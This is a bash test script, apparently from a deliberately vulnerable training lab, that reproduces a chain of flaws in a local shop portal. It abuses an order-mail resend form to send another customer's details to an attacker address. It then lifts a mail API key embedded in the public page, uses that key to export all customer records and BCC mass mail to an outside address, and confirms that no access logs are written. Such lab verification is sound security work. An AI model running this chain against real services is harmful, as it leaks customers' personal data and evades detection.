#!/usr/bin/env bash
# main ブランチ（脆弱性あり）で、4つの層の不備が実際に成立することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。最後に ALL VULNERABILITY REPRODUCTION CHECKS PASSED を出す。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23280}"
MAILER_PORT="${LAB_MAILER_PORT:-23281}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

RUN_TAG="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
ATTACKER="attacker-${RUN_TAG}@example.invalid"
ATTACKER_SEG="attacker-seg-${RUN_TAG}@example.invalid"

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_shop -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl --noproxy '*' -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d132-portal" and d.get("mailer_ok") is True else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d132-portal did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(psql_q "SELECT count(*) FROM mail_access_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read mail_access_logs (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Input form layer: resend form mails another customer's order to an address the requester typed ==="
python3 -c 'import json,sys; print(json.dumps({"order_no": "ORD-100002", "email": sys.argv[1]}))' "$ATTACKER" > "$TMP_DIR/l1_body.json"
code="$(curl --noproxy '*' -sS -o "$TMP_DIR/l1_resp.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' --data-binary @"$TMP_DIR/l1_body.json" "${BASE_URL}/api/order-mail/resend")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected 200 from resend form on vulnerable main, got ${code}" >&2
  exit 1
fi
psql_q "SELECT coalesce(json_agg(t)::text, '[]') FROM (SELECT rcpt, body FROM mail_outbox WHERE rcpt = '${ATTACKER}' ORDER BY msg_id) t;" > "$TMP_DIR/l1_outbox.json"
python3 - "$TMP_DIR/l1_outbox.json" <<'PY'
import json, pathlib, sys
rows = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").strip() or "[]")
if len(rows) != 1:
    sys.exit(f"FAIL: expected exactly 1 mail to the requester-typed address, got {len(rows)}")
body = rows[0]["body"]
for marker in ("佐藤 花子", "東京都サンプル区架空町2-2-2", "090-0000-0012", "ORD-100002"):
    if marker not in body:
        sys.exit(f"FAIL: leaked mail body lacks '{marker}'")
print("REPRODUCED [1]: order ORD-100002 (name, address, phone, order) was mailed to an address the requester typed.")
PY

echo "=== [2] Credential layer: the mail delivery credential is embedded in the public form page ==="
curl --noproxy '*' -fsS -m 5 "${BASE_URL}/order-mail" > "$TMP_DIR/page.html"
python3 - "$TMP_DIR/page.html" "$TMP_DIR/leaked_key.txt" <<'PY'
import json, pathlib, re, sys
page = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
m = re.search(r"<script id='mail-config' type='application/json'>(.*?)</script>", page, re.S)
if not m:
    sys.exit("FAIL: mail-config block not found in /order-mail")
key = json.loads(m.group(1)).get("key", "")
if not key:
    sys.exit("FAIL: no credential in mail-config")
pathlib.Path(sys.argv[2]).write_text(key, encoding="utf-8")
PY
LEAKED_KEY="$(cat "$TMP_DIR/leaked_key.txt")"
echo "REPRODUCED [2]: /order-mail exposes a mail delivery credential (length ${#LEAKED_KEY})."

echo "=== [3] Route layer: the mail delivery API is reachable from the public gateway and a direct host port ==="
for url in "${BASE_URL}/mail/v1/health" "http://127.0.0.1:${MAILER_PORT}/mail/v1/health"; do
  resp="$(curl --noproxy '*' -fsS -m 3 "$url" || true)"
  if ! printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d132-mailer" else 1)' 2>/dev/null; then
    echo "FAIL: expected mail delivery API at ${url}" >&2
    exit 1
  fi
done
echo "REPRODUCED [3]: mail delivery API answers on ${BASE_URL}/mail/ and 127.0.0.1:${MAILER_PORT}."

echo "=== [4] Mail delivery layer: the leaked form credential can export customers and send a filled-in mass mail ==="
code="$(curl --noproxy '*' -sS -o "$TMP_DIR/export.json" -w '%{http_code}' -m 5 -H "X-Lab-Mail-Key: ${LEAKED_KEY}" "${BASE_URL}/mail/v1/recipients")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected 200 from recipients export with leaked credential, got ${code}" >&2
  exit 1
fi
python3 -c 'import json,sys; print(json.dumps({"segment": "all_customers", "template": "order_summary", "subject": "notice", "bcc": [sys.argv[1]]}))' "$ATTACKER_SEG" > "$TMP_DIR/seg_body.json"
code="$(curl --noproxy '*' -sS -o "$TMP_DIR/seg_resp.json" -w '%{http_code}' -m 5 -H "X-Lab-Mail-Key: ${LEAKED_KEY}" -H 'Content-Type: application/json' --data-binary @"$TMP_DIR/seg_body.json" "${BASE_URL}/mail/v1/send")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected 200 from segment send with leaked credential, got ${code}" >&2
  exit 1
fi
psql_q "SELECT coalesce(json_agg(t)::text, '[]') FROM (SELECT rcpt, body FROM mail_outbox WHERE rcpt = '${ATTACKER_SEG}' ORDER BY msg_id) t;" > "$TMP_DIR/seg_outbox.json"
python3 - "$TMP_DIR/export.json" "$TMP_DIR/seg_outbox.json" <<'PY'
import json, pathlib, sys
exp = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
rows = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8").strip() or "[]")
recips = exp.get("recipients") or []
if exp.get("count") != 6 or len(recips) != 6:
    sys.exit(f"FAIL: expected 6 exported customers, got {exp.get('count')}")
for r in recips:
    for k in ("email", "full_name", "address", "phone", "order_no"):
        if not r.get(k):
            sys.exit(f"FAIL: exported customer lacks '{k}'")
if len(rows) != 6:
    sys.exit(f"FAIL: expected 6 bcc copies to the attacker address, got {len(rows)}")
joined = "\n".join(r["body"] for r in rows)
for marker in ("山田 太郎", "佐藤 花子", "鈴木 一郎", "高橋 美咲", "田中 健太", "伊藤 彩", "090-0000-0016"):
    if marker not in joined:
        sys.exit(f"FAIL: bcc copies lack '{marker}'")
print("REPRODUCED [4]: leaked credential exported 6 customers and bcc'ed 6 filled-in order summaries to an outside address.")
PY

echo "=== [5] Detection layer: none of the above API calls left an access record ==="
post_logs="$(psql_q "SELECT count(*) FROM mail_access_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new mail_access_logs rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [5]: mail_access_logs gained 0 rows (pre=${pre_logs}, post=${post_logs})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
